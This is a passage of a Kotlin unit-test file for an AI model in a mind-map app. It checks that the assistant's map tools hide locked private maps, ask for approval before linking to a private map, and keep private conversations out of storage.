        val off = Turn(null, NO_PRIVATE).also { it.private = true }.run("create_map", "title" to "Plans", "private" to true)
        assertFalse(off.ok)
        assertTrue(off.text, "has to be private" in off.text)
        view.value = PrivateView(locked = true)
        assertFalse(Turn(null).also { it.private = true }.run("create_map", "title" to "Plans").ok)
        assertEquals(before, maps.maps.value!!.size)
    }

    @Test
    fun `a new map's id ends at random, so it never tells that a map out of reach has its title`() = runBlocking {
        map("Journal", "Dreams", private = true)
        view.value = PrivateView(locked = true)

        for (title in listOf("Journal", "Nothing like it")) {
            val id = Turn(null, NO_PRIVATE).run("create_map", "title" to title).step.mapId!!
            assertTrue(id, Regex("${ideaKey(title)}-[a-z0-9]{6}").matches(id))
        }
    }

    @Test
    fun `a private map out of reach as the idea's map answers as a missing one, and nothing names it`() = runBlocking {
        val trip = map("Trip", "Flights")
        val journal = map("Journal", "Dreams", private = true)
        tools.showing(journal, Screen(journal, listOf(ScreenIdea("dreams", listOf(0), "Dreams", 2))))

        for ((allowed, lock) in listOf(NO_PRIVATE to false, EVERYTHING to true)) {
            view.value = PrivateView(locked = lock)
            val turn = Turn(null, allowed)

            for ((name, fields) in listOf("link_to_map" to listOf("node_id" to "dreams", "to_map" to trip), "make_map_of_its_own" to listOf("node_id" to "dreams"))) {
                val missing = turn.run(name, MAP_FIELD to "nowhere", *fields.toTypedArray())
                val out = turn.run(name, MAP_FIELD to journal, *fields.toTypedArray())
                assertEquals(missing.text.replace("nowhere", journal), out.text)
                assertNull(out.step.mapId)
                assertTrue((turn.tool(name).approval(input(MAP_FIELD to journal, *fields.toTypedArray()), turn) as? Approval.ChangeOtherMap)?.mapId != journal)
                assertNull(turn.tool(name).preview(input(MAP_FIELD to journal, *fields.toTypedArray()), turn).mapId)
                assertFalse(turn.tool(name).preview(input(MAP_FIELD to journal, *fields.toTypedArray()), turn).names.contains("Journal"))
            }

            assertTrue(turn.touched.none { it.first == journal })
        }
    }

    @Test
    fun `every map a list counts is touched, and a private map kept open while the rest are locked is in reach`() = runBlocking {
        val trip = map("Trip")
        val journal = map("Journal", private = true)
        val turn = Turn(null)
        assertTrue(turn.run("list_maps", PRIVATE_FIELD to true, "limit" to 1).text.contains("…and 1 more"))
        assertEquals(setOf(Triple(journal, false, true), Triple(trip, false, false)), turn.touched.toSet())

        view.value = PrivateView(locked = true, keptOpen = setOf(journal))
        assertTrue(Turn(null).run("list_maps", PRIVATE_FIELD to true).text.contains("(id: $journal)"))
    }

    @Test
    fun `asked for private maps, a conversation leaves the storage, and the maps its turn made are its Undo's`() = runBlocking {
        map("Journal", "Dreams", private = true)
        val maker = ScriptedMaker()
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
        val folder = File(files, "assistant")

        try {
            val session = AssistantSession(scope, FakeMakers(client = maker), app, app, tools::keepVersion, { EVERYTHING }, ConversationStore(folder), FakePrivateMaps())
            maker.answers("Hello.")
            val id = session.begin(null)
            session.send(id, "Hi", where = Where(TurnPlace(null, null, null)))
            until { session.state.value.conversations[id]?.turns?.lastOrNull()?.end != null }
            assertTrue(folder.walk().any { it.isFile })

            maker.calls(ScriptedMaker.call("c1", "list_maps", """{"$PRIVATE_FIELD":true}""")).calls(ScriptedMaker.call("c2", "create_map", """{"title":"Plans"}""")).answers("Done.")
            session.send(id, "Make a map of my plans", where = Where(TurnPlace(null, null, null)))
            until { session.state.value.conversations[id]?.turns?.lastOrNull()?.end != null }

            val conversation = session.state.value.conversations.getValue(id)
            assertTrue(conversation.private)
            assertTrue(folder.walk().none { it.isFile })
            val made = conversation.turns.last().changes.single()
            assertTrue(made.made)
            assertNull(made.before)
            assertTrue(maps.summary(made.mapId)!!.metadata.isPrivate)
        } finally {
            scope.cancel()
        }
    }

    @Test
    fun `open_map never ends a presentation or a study session`() = runBlocking {
        val trip = map("Trip", "Flights")
        val budget = map("Budget")
        val screen = Screen(trip, listOf(ScreenIdea("flights", listOf(0), "Flights", 0))).also { it.presenting = true }
        tools.showing(trip, screen)

        val refused = Turn(trip).run("open_map", MAP_FIELD to budget)
        assertFalse(refused.ok)
        assertTrue(refused.text, "presenting or studying" in refused.text)
        assertNull(withTimeoutOrNull(200) { openings.openings.first() })
    }

    @Test
    fun `a public conversation asking for a private map while they're locked is told just that`() = runBlocking {
        view.value = PrivateView(locked = true)
        val refused = Turn(null).run("create_map", "title" to "Diary", "private" to true)
        assertFalse(refused.ok)
        assertTrue(refused.text, refused.text.startsWith("Private maps are off for the assistant or locked now"))
    }

    @Test
    fun `link_to_map asks about a private map first, so its title never reaches a kept conversation`() = runBlocking {
        val budget = map("Budget", "Rent")
        val journal = map("Journal", "Dreams", private = true)
        tools.showing(budget, Screen(budget, listOf(ScreenIdea("rent", listOf(0), "Rent", 0))))
        val maker = ScriptedMaker()
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
        val folder = File(files, "assistant")

        try {
            val session = AssistantSession(scope, FakeMakers(client = maker), app, app, tools::keepVersion, { EVERYTHING }, ConversationStore(folder), FakePrivateMaps().also { it.private += journal })
            maker.calls(ScriptedMaker.call("c1", "link_to_map", """{"map":"$budget","node_id":"rent","to_map":"$journal"}""")).answers("Done.")
            val id = session.begin(null)
            session.send(id, "Link Rent to my journal", where = Where(TurnPlace(null, null, null)))
            until { session.state.value.running[id]?.question != null }
            assertEquals(Approval.ChangeOtherMap(journal, "Journal"), session.state.value.running.getValue(id).question!!.approval)
            session.answer(id, true)
            until { session.state.value.conversations[id]?.turns?.lastOrNull()?.end != null }

            assertTrue(session.state.value.conversations.getValue(id).private)
            assertTrue(folder.walk().filter { it.isFile }.none { "Journal" in it.readText() })
        } finally {
            scope.cancel()
        }
    }

    private suspend fun until(done: () -> Boolean) {
        withTimeout(10_000) {
            while (!done()) {
                delay(20)
            }
        }
    }

    private companion object {
        val APP_TOOLS = listOf("list_maps", "search_maps", "create_map", "open_map", "link_to_map", "make_map_of_its_own")
    }
}
